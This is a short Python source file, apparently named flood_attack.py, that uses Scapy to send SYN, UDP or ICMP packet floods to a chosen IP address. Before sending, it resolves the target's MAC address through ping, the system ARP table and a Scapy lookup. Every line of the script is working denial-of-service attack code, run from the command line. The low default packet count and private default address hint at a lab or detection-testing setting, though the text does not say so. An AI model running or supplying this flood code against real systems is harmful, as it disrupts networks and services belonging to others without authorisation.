import os
import re
import subprocess
import sys
from scapy.all import Ether, IP, TCP, UDP, ICMP, getmacbyip, send, sendp


def resolve_mac(target_ip):
    """Warm up the OS ARP cache and resolve the target's MAC address."""
    ping_cmd = (
        ["ping", "-n", "1", "-w", "1000", target_ip]
        if os.name == "nt"
        else ["ping", "-c", "1", "-W", "1", target_ip]
    )
    try:
        subprocess.run(ping_cmd, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL, timeout=3)
    except Exception:
        pass

    # Check OS ARP table first (most reliable on multi-adapter Windows hosts)
    try:
        out = subprocess.check_output(["arp", "-a", target_ip], text=True, stderr=subprocess.DEVNULL, timeout=3)
        m = re.search(r"([0-9a-fA-F]{2}(?:[:-][0-9a-fA-F]{2}){5})", out)
        if m:
            return m.group(1).replace("-", ":").lower()
    except Exception:
        pass

    # Fallback to Scapy ARP lookup
    try:
        mac = getmacbyip(target_ip)
        if mac and mac.lower() != "ff:ff:ff:ff:ff:ff":
            return mac.lower()
    except Exception:
        pass

    return None


if len(sys.argv) < 2:
    print("usage: python flood_attack.py [syn|udp|icmp] [target_ip] [count]")
    sys.exit(1)

mode = sys.argv[1].lower()
target = sys.argv[2] if len(sys.argv) > 2 else "10.145.114.207"
count = int(sys.argv[3]) if len(sys.argv) > 3 else 300

if mode == "syn":
    pkt = IP(dst=target) / TCP(dport=8081, flags="S")
elif mode == "udp":
    pkt = IP(dst=target) / UDP(dport=9999)
elif mode == "icmp":
    pkt = IP(dst=target) / ICMP()
else:
    print("usage: python flood_attack.py [syn|udp|icmp] [target_ip] [count]")
    sys.exit(1)

mac = resolve_mac(target)
if mac:
    print(f"Sending {count} {mode.upper()} packets to {target} (MAC {mac})...")
    sendp(Ether(dst=mac) / pkt, count=count, inter=0.002, verbose=False)
else:
    print(f"Sending {count} {mode.upper()} packets to {target} (L3 fallback)...")
    send(pkt, count=count, inter=0.002, verbose=False)

print(f"Done: sent {count} {mode.upper()} packets.")
